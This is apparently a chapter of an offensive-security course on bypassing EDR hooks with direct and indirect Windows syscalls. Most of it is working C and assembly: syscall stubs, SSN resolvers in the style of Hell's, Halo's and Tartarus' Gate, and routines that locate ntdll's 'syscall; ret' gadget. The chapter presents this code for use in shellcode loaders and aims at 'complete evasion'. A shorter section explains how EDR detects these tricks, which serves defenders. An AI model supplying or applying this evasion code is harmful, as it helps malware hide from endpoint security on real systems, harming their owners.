# 14 - Direct & Indirect Syscalls

## The Core Idea

EDR hooks ntdll.dll functions - the last user-mode layer before the kernel. Direct and indirect syscalls bypass these hooks by executing the `syscall` instruction without going through the hooked code in ntdll.

```
Normal (hooked) path:
  Your code → ntdll!NtAllocateVirtualMemory → JMP to EDR → EDR logs → trampoline → syscall → kernel

Direct syscall:
  Your code → syscall instruction (in your binary) → kernel
  ntdll is never called. EDR hook never runs.

Indirect syscall:
  Your code → set up args + syscall number → JMP to ntdll's syscall;ret gadget → kernel
  ntdll hook code is skipped but the final syscall instruction executes FROM ntdll.
```

## System Service Numbers (SSNs)

Every NT function has a corresponding **System Service Number** (SSN) - an index into the kernel's System Service Descriptor Table (SSDT). The SSN tells the kernel which function to call.

```asm
; ntdll!NtAllocateVirtualMemory on Windows 10 21H2:
mov r10, rcx           ; move 1st arg (calling convention)
mov eax, 0x18          ; SSN = 0x18
syscall                ; enter kernel, dispatch to SSDT[0x18]
ret
```

**The problem:** SSNs change between Windows versions. `NtAllocateVirtualMemory` might be `0x18` on one build and `0x19` on another. Hardcoding SSNs means your tool only works on one Windows version.

### SSN Table (Example - Varies By Build)

| Function | Win10 1809 | Win10 21H2 | Win11 22H2 |
|----------|-----------|-----------|-----------|
| NtAllocateVirtualMemory | 0x18 | 0x18 | 0x18 |
| NtProtectVirtualMemory | 0x50 | 0x50 | 0x50 |
| NtWriteVirtualMemory | 0x3A | 0x3A | 0x3A |
| NtCreateThreadEx | 0xC2 | 0xC7 | 0xCF |
| NtOpenProcess | 0x26 | 0x26 | 0x26 |
| NtCreateSection | 0x4A | 0x4A | 0x4A |
| NtMapViewOfSection | 0x28 | 0x28 | 0x28 |

Some SSNs are stable across versions (like `NtAllocateVirtualMemory` at 0x18), others shift.

## Direct Syscalls

### The Simplest Approach: Hardcoded SSN

```asm
; x64 Windows - NtAllocateVirtualMemory via direct syscall
section .text
global NtAllocateVirtualMemory_Direct

NtAllocateVirtualMemory_Direct:
    mov r10, rcx          ; calling convention: arg1 goes to r10
    mov eax, 0x18         ; SSN for NtAllocateVirtualMemory
    syscall               ; transition to kernel
    ret                   ; return to caller
```

Call it from C:
```c
extern NTSTATUS NtAllocateVirtualMemory_Direct(
    HANDLE ProcessHandle,
    PVOID *BaseAddress,
    ULONG_PTR ZeroBits,
    PSIZE_T RegionSize,
    ULONG AllocationType,
    ULONG Protect
);

// Usage - looks like a normal API call but goes straight to kernel
PVOID base = NULL;
SIZE_T size = 4096;
NtAllocateVirtualMemory_Direct(GetCurrentProcess(), &base, 0, &size,
                                MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
```

**Problem:** Hardcoded SSN - breaks on other Windows versions.

## SysWhispers - Automated Syscall Stub Generation

### SysWhispers1

Generates assembly stubs with hardcoded SSNs for each Windows version. At runtime, detects the OS version and uses the right SSN:

```asm
NtAllocateVirtualMemory:
    mov r10, rcx
    cmp dword ptr [version], WIN10_21H2
    je  _win10_21h2
    cmp dword ptr [version], WIN11_22H2
    je  _win11_22h2
    ; ...
_win10_21h2:
    mov eax, 0x18
    syscall
    ret
_win11_22h2:
    mov eax, 0x18
    syscall
    ret
```

**Problem:** Generates large stubs with many version checks. The pattern of `mov r10, rcx; mov eax, imm32; syscall` in your binary is now a signature itself.

### SysWhispers2

Instead of version branching, resolves SSNs at runtime by sorting ntdll's Zw functions:

```
Insight: SSNs are assigned in alphabetical order of Zw function names.

ntdll exports:
  ZwAcceptConnectPort          → SSN 0
  ZwAccessCheck                → SSN 1
  ZwAccessCheckAndAuditAlarm   → SSN 2
  ...
  ZwAllocateVirtualMemory      → SSN 0x18
  ...

Algorithm:
  1. Walk ntdll's export table
  2. Collect all Zw* function addresses
  3. Sort them by address (they're sequential in memory)
  4. The index in the sorted list IS the SSN
```

```c
// Pseudocode for SSN resolution
DWORD get_ssn(const char *func_name) {
    // Get all Zw* exports from ntdll
    // Sort by function address
    // Find target function in sorted list
    // Its index = SSN
    
    DWORD ssn = 0;
    for (each export in sorted_list) {
        if (strcmp(export.name, func_name) == 0)
            return ssn;
        ssn++;
    }
}
```

**Problem:** Still executes `syscall` from your own code. EDR call stack analysis sees the return address in your binary, not in ntdll.dll.

### SysWhispers3

Adds **indirect syscall** support - the `syscall` instruction executes from inside ntdll.dll, not your binary. Covered below.

## Hell's Gate

Resolves SSNs by reading them directly from the (potentially hooked) ntdll function at runtime.

**The insight:** Even when a function is hooked, the EDR only overwrites the first few bytes (the JMP). The SSN is in `mov eax, <SSN>` which is bytes 4-8 of the function. If the hook is a 5-byte JMP, it overwrites the first instruction but the SSN assignment (starting at byte 3) might still be intact.

**Wait - a 5-byte JMP overwrites bytes 0-4, and `mov eax, SSN` starts at byte 3.** So on most hooks, the SSN bytes ARE overwritten. Hell's Gate handles this:

```c
DWORD HellsGate(PVOID func_addr) {
    BYTE *func = (BYTE*)func_addr;

    // Case 1: Function is NOT hooked (clean)
    // Bytes: 4C 8B D1   B8 XX XX 00 00
    //        mov r10,rcx mov eax, SSN
    if (func[0] == 0x4C && func[1] == 0x8B && func[2] == 0xD1 &&
        func[3] == 0xB8 && func[6] == 0x00 && func[7] == 0x00) {
        // SSN is at bytes 4-5
        return *(DWORD*)(func + 4);
    }

    // Case 2: Function IS hooked - can't read SSN directly
    // Fall back to reading a neighboring function
    return FAILED;
}
```

**When the function is hooked, Hell's Gate fails.** That's where Halo's Gate comes in.

## Halo's Gate

Extension of Hell's Gate. When the target function is hooked, look at **neighboring functions** (the one above or below in ntdll's export table). SSNs are sequential, so:

```
If NtAllocateVirtualMemory (SSN 0x18) is hooked, but
   NtOpenProcess (SSN 0x26) is NOT hooked:
   
   Distance = 0x26 - 0x18 = 14 functions apart
   Read NtOpenProcess's SSN from its clean bytes = 0x26
   Target SSN = 0x26 - 14 = 0x18  ✓
```

```c
DWORD HalosGate(PVOID func_addr) {
    BYTE *func = (BYTE*)func_addr;

    // Try direct read first (Hell's Gate)
    if (func[0] == 0x4C && func[1] == 0x8B && func[2] == 0xD1 &&
        func[3] == 0xB8) {
        return *(DWORD*)(func + 4);
    }

    // Function is hooked - search neighbors
    // Syscall stubs in ntdll are evenly spaced (32 bytes apart on most versions)
    
    // Search downward (next functions)
    for (int i = 1; i < 500; i++) {
        BYTE *neighbor = func + (i * 32);  // 32 bytes per stub (typical)
        if (neighbor[0] == 0x4C && neighbor[1] == 0x8B && neighbor[2] == 0xD1 &&
            neighbor[3] == 0xB8) {
            // Found an unhooked neighbor
            DWORD neighbor_ssn = *(DWORD*)(neighbor + 4);
            return neighbor_ssn - i;  // Our SSN = neighbor's SSN - distance
        }
    }

    // Search upward (previous functions)
    for (int i = 1; i < 500; i++) {
        BYTE *neighbor = func - (i * 32);
        if (neighbor[0] == 0x4C && neighbor[1] == 0x8B && neighbor[2] == 0xD1 &&
            neighbor[3] == 0xB8) {
            DWORD neighbor_ssn = *(DWORD*)(neighbor + 4);
            return neighbor_ssn + i;  // Our SSN = neighbor's SSN + distance
        }
    }

    return FAILED;
}
```

## Tartarus' Gate

Handles EDRs that hook **many consecutive functions** (multiple neighbors also hooked). Tartarus' Gate looks for the `mov eax` pattern differently, accounting for additional bytes the EDR might insert:

```c
DWORD TartarusGate(PVOID func_addr) {
    BYTE *func = (BYTE*)func_addr;

    // Standard check (clean function)
    if (func[0] == 0x4C && func[3] == 0xB8) {
        return *(DWORD*)(func + 4);
    }

    // Hooked - search further and handle different hook sizes
    // Some EDRs use larger hooks (10-14 bytes), shifting the SSN pattern

    // Search neighbors, but check deeper into each function
    // because the hook might not be at the standard offset
    for (int i = 1; i < 500; i++) {
        // Check both up and down
        for (int dir = -1; dir <= 1; dir += 2) {
            BYTE *neighbor = func + (dir * i * 32);
            
            // Check multiple offsets within the function
            for (int offset = 0; offset < 20; offset++) {
                if (neighbor[offset] == 0x4C && neighbor[offset + 1] == 0x8B &&
                    neighbor[offset + 2] == 0xD1 && neighbor[offset + 3] == 0xB8) {
                    DWORD ssn = *(DWORD*)(neighbor + offset + 4);
                    return (dir == 1) ? ssn - i : ssn + i;
                }
            }
        }
    }
    return FAILED;
}
```

## Indirect Syscalls

Direct syscalls have one major weakness: the `syscall` instruction executes from **your code**, not from ntdll.dll. EDR kernel-level analysis checks the call stack:

```
Direct syscall - detected:
  Return address: 0x7FF6A0001234 ← inside your_loader.exe (unbacked or unknown module)
  EDR: "syscall came from outside ntdll - suspicious!"

Indirect syscall - clean:
  Return address: 0x7FFB10012345 ← inside ntdll.dll
  EDR: "syscall came from ntdll - looks normal"
```

### How Indirect Syscalls Work

Instead of executing `syscall` yourself, you:
1. Set up the arguments and SSN (in your code)
2. `JMP` to the `syscall; ret` gadget inside the legitimate ntdll.dll

```asm
; Direct syscall (return address points to YOUR code):
NtAllocateVirtualMemory_Direct:
    mov r10, rcx
    mov eax, 0x18
    syscall           ; ← this address (in your code) is on the stack
    ret

; Indirect syscall (return address points to ntdll):
NtAllocateVirtualMemory_Indirect:
    mov r10, rcx
    mov eax, 0x18
    jmp [syscall_addr] ; ← jump to ntdll's "syscall; ret" gadget
                       ; The return address on the stack points to ntdll
```

### Finding the Syscall Gadget

You need to find the `syscall; ret` (bytes `0F 05 C3`) instruction inside ntdll.dll:

```c
PVOID find_syscall_gadget() {
    HMODULE ntdll = GetModuleHandle("ntdll.dll");

    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)ntdll;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((BYTE*)ntdll + dos->e_lfanew);
    PIMAGE_SECTION_HEADER sec = IMAGE_FIRST_SECTION(nt);

    // Find .text section
    for (int i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (memcmp(sec[i].Name, ".text", 5) == 0) {
            BYTE *start = (BYTE*)ntdll + sec[i].VirtualAddress;
            DWORD size = sec[i].Misc.VirtualSize;

            // Search for syscall; ret pattern (0F 05 C3)
            for (DWORD j = 0; j < size - 2; j++) {
                if (start[j] == 0x0F && start[j+1] == 0x05 && start[j+2] == 0xC3) {
                    return &start[j];
                }
            }
        }
    }
    return NULL;
}
```

### Better: Use Each Function's Own Syscall Gadget

Instead of using a random `syscall; ret` in ntdll, use the one that belongs to the function you're impersonating. This way the return address matches exactly where ntdll would normally execute:

```c
PVOID get_syscall_addr(const char *func_name) {
    BYTE *func = (BYTE*)GetProcAddress(GetModuleHandle("ntdll.dll"), func_name);

    // Walk forward through the function looking for syscall; ret
    for (int i = 0; i < 32; i++) {
        if (func[i] == 0x0F && func[i+1] == 0x05) {
            return &func[i];  // Address of the syscall instruction in this function
        }
    }
    return NULL;
}

// Now the call stack shows:
// Return addr → ntdll!NtAllocateVirtualMemory + 0x12 (exactly where it should be)
```

### Putting It Together: Full Indirect Syscall

```asm
; Data
syscall_addr dq 0    ; filled at runtime with ntdll's syscall;ret address
ssn          dd 0    ; filled at runtime with resolved SSN

; Indirect syscall stub
NtAllocateVirtualMemory_Indirect:
    mov r10, rcx                  ; calling convention
    mov eax, dword ptr [ssn]     ; load SSN
    jmp qword ptr [syscall_addr] ; jump to ntdll's syscall;ret
    ; When syscall;ret executes, the return address on the stack
    ; points to wherever NtAllocateVirtualMemory_Indirect was called from
    ; BUT the syscall instruction's location is inside ntdll
```

```c
// C initialization
void init_indirect_syscall() {
    // Resolve SSN (using Halo's Gate or sorted Zw trick)
    ssn = resolve_ssn("NtAllocateVirtualMemory");

    // Find the syscall;ret gadget in the real NtAllocateVirtualMemory
    syscall_addr = get_syscall_addr("NtAllocateVirtualMemory");
}

// Now call normally
PVOID base = NULL;
SIZE_T size = 4096;
NTSTATUS status = NtAllocateVirtualMemory_Indirect(
    GetCurrentProcess(), &base, 0, &size,
    MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
```

## How EDR Detects Syscalls

### Call Stack Analysis (Most Effective)

Even with indirect syscalls, the full call stack can reveal the truth:

```
Legitimate call stack:
  ntdll!NtAllocateVirtualMemory+0x14    ← syscall from here
  kernelbase!VirtualAlloc+0x45          ← called from kernelbase
  notepad!WinMain+0x123                 ← called from notepad

Suspicious call stack (direct syscall):
  your_loader.exe+0x1234                ← syscall from here (not in ntdll!)

Suspicious call stack (indirect syscall, partially spoofed):
  ntdll!NtAllocateVirtualMemory+0x14    ← syscall from ntdll ✓
  your_loader.exe+0x5678                ← but caller is unknown module ✗
```

Indirect syscalls fix the **immediate** return address (the syscall instruction is in ntdll) but the **caller's** return address still points to your code. A full stack walk exposes this.

**Countermeasure:** Call stack spoofing (Chapter 16) fakes the entire call chain.

### Syscall Instruction Scanning

EDR's kernel driver can scan the user-mode return address when a syscall arrives:

```c
// Kernel-side check (simplified concept):
void CheckSyscall(PKTRAP_FRAME TrapFrame) {
    PVOID returnAddr = (PVOID)TrapFrame->Rip;  // where in user mode the syscall came from

    // Check if return address is inside ntdll.dll
    if (!IsAddressInModule(returnAddr, "ntdll.dll")) {
        // Direct syscall detected!
        LogAlert("Direct syscall from 0x%p", returnAddr);
    }
}
```

This detects direct syscalls but NOT indirect syscalls (since the return address IS in ntdll).

### Unbacked Memory Detection

If the caller (one frame above the syscall) is in memory that's not backed by a known module, it's likely shellcode:

```
Stack frame 2: 0x1A0040500 → not in any module → unbacked → SHELLCODE
```

This is why module stomping matters - if your code runs from inside `mshtml.dll`'s memory, the return address looks legitimate.

### Thread Start Address Verification

When a new thread is created (even via syscall), the kernel knows its start address. If the start address is in unbacked memory, it's flagged.

### Behavioral Correlation

Individual syscalls might look clean, but the **sequence** is suspicious:

```
1. NtAllocateVirtualMemory (RW)     ← allocate
2. NtWriteVirtualMemory             ← write shellcode
3. NtProtectVirtualMemory (RW→RX)   ← make executable
4. NtCreateThreadEx                 ← execute

Even if each call bypassed hooks, the PATTERN is the injection pattern.
```

Kernel callbacks see this sequence and flag it regardless of how each individual call was made.

## Practical Considerations

### When to Use Direct vs Indirect Syscalls

| Scenario | Use |
|----------|-----|
| Basic EDR with only user-mode hooks | Direct syscalls (simpler, sufficient) |
| EDR with call stack checking (return address validation) | Indirect syscalls (must appear from ntdll) |
| EDR with full stack walk | Indirect syscalls + call stack spoofing |
| EDR with kernel-level ETW | Syscalls alone aren't enough - need behavioral evasion too |

### Common Mistakes

1. **Using hardcoded SSNs** - breaks on different Windows versions
2. **Using the same syscall gadget for all functions** - looks unnatural in the call stack
3. **Ignoring the full call stack** - the immediate return address is ntdll, but the next frame is your loader
4. **Not handling WoW64** - 32-bit processes on 64-bit Windows use a different syscall mechanism (`WoW64SystemServiceCall`)

## Tools and Implementations

| Tool | Technique | Notes |
|------|-----------|-------|
| SysWhispers | Direct syscalls, version-branched | Original, now outdated |
| SysWhispers2 | Direct syscalls, sorted Zw trick | Runtime SSN resolution |
| SysWhispers3 | Indirect syscalls | Adds JMP-to-ntdll support |
| Hell's Gate | SSN from function bytes | Fails if function is hooked |
| Halo's Gate | SSN from neighbor functions | Handles single hooked functions |
| Tartarus' Gate | SSN deep search | Handles multiple consecutive hooks |
| RecycledGate | SSN + gadget reuse | Uses different function's syscall gadget |
| FreshyCalls | Sorted Zw technique | Clean implementation |
| ParallelSyscalls | SSN from suspended process | Maps fresh ntdll from new process |

---

## Key Takeaways

1. Direct syscalls bypass user-mode hooks by calling the kernel directly - no ntdll code runs
2. SSNs change per Windows build - dynamic resolution (Halo's Gate, sorted Zw) is required for portability
3. Hell's Gate reads SSNs from function bytes; Halo's Gate uses neighbors when the target is hooked
4. Direct syscalls are detected by checking if the return address is outside ntdll
5. Indirect syscalls fix this by jumping to ntdll's `syscall; ret` gadget - the return address is in ntdll
6. Full stack walks still expose the caller - combine with call stack spoofing for complete evasion
7. Kernel-level behavioral analysis detects the injection pattern regardless of how individual calls are made
8. Syscalls alone aren't a silver bullet - they must be combined with other techniques for effective evasion

---

[← Previous: 13 - Module Stomping](13-module-stomping.md) | [Next: 15 - Unhooking Techniques →](15-unhooking.md)
